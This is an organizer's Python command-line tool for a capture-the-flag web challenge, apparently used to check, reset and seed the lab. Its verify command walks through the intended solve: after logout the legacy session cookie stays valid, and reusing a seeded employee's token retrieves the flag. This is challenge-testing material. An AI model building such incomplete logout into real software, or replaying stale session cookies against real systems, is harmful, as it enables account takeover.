#!/usr/bin/env python3
"""Private organizer CLI for COOKIE AFTERLIFE (not exposed over HTTP)."""

import argparse
import os
import secrets
import sys

# Ensure project root is importable
PROJECT_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
if PROJECT_ROOT not in sys.path:
    sys.path.insert(0, PROJECT_ROOT)

from backend.app import create_app
from backend.config import Config
from database.db import db_session
from database.seed import LEGACY_EMPLOYEE_USERNAME, reset_challenge_data, seed_database


def cmd_health(_args) -> int:
    app = create_app()
    client = app.test_client()
    resp = client.get("/health")
    print(f"HTTP {resp.status_code}: {resp.get_json()}")
    return 0 if resp.status_code == 200 else 1


def cmd_reseed(_args) -> int:
    seed_database(Config.DATABASE_PATH)
    print(f"Seeded fixtures verified in {Config.DATABASE_PATH}")
    return 0


def cmd_reset(_args) -> int:
    reset_challenge_data(Config.DATABASE_PATH)
    print(f"Challenge data reset and re-seeded in {Config.DATABASE_PATH}")
    return 0


def cmd_verify(_args) -> int:
    app = create_app()
    client = app.test_client()

    # 1. Register & login as ordinary participant
    uname = f"org_check_{secrets.token_hex(4)}"
    pw = secrets.token_urlsafe(12)
    r_reg = client.post("/register", json={"username": uname, "password": pw})
    assert r_reg.status_code == 201, f"Registration failed: {r_reg.data}"

    r_login = client.post("/login", json={"username": uname, "password": pw})
    assert r_login.status_code == 200, f"Login failed: {r_login.data}"

    # 2. Verify ordinary user cannot access archive
    r_denied = client.get("/api/archive/records")
    assert r_denied.status_code == 403, f"Expected 403 for user, got {r_denied.status_code}"

    # 3. Logout (revokes NX-AUTH, leaves NX-LEGACY active)
    r_logout = client.post("/session/logout", headers={"Accept": "application/json"})
    assert r_logout.status_code == 200, f"Logout failed: {r_logout.data}"

    r_diag = client.get("/session/status?format=json")
    diag = r_diag.get_json()
    assert diag["session_status"] == "authenticated", f"Expected fallback auth, got {diag}"
    assert "NX-LEGACY" in diag["auth_mechanism"], f"Expected NX-LEGACY fallback, got {diag}"

    # 4. Retrieve seeded legacy employee token & exploit fallback
    with db_session(app.config["DATABASE_PATH"]) as conn:
        row = conn.execute(
            """
            SELECT l.token FROM legacy_sessions l
            JOIN users u ON u.id = l.user_id
            WHERE u.username = ? AND l.is_active = 1
            """,
            (LEGACY_EMPLOYEE_USERNAME,),
        ).fetchone()
        assert row is not None, "Seeded legacy employee session missing!"
        emp_legacy_token = row["token"]

    client.set_cookie("NX-LEGACY", emp_legacy_token, domain="localhost")
    r_win = client.get("/api/archive/records")
    assert r_win.status_code == 200, f"Exploit failed with {r_win.status_code}: {r_win.data}"
    data = r_win.get_json()
    assert data.get("flag") == app.config["CTF_FLAG"], "Returned flag mismatch!"

    print(f"[PASS] Challenge verification succeeded. Flag retrieved: {data['flag']}")
    return 0


def main() -> int:
    parser = argparse.ArgumentParser(description="COOKIE AFTERLIFE Organizer Management CLI")
    sub = parser.add_subparsers(dest="command", required=True)
    sub.add_parser("health", help="Check application and database health")
    sub.add_parser("reseed", help="Ensure seeded legacy fixtures exist")
    sub.add_parser("reset", help="Wipe runtime data and re-seed fresh fixtures")
    sub.add_parser("verify", help="Run end-to-end challenge exploit verification")

    args = parser.parse_args()
    handlers = {
        "health": cmd_health,
        "reseed": cmd_reseed,
        "reset": cmd_reset,
        "verify": cmd_verify,
    }
    return handlers[args.command](args)


if __name__ == "__main__":
    sys.exit(main())
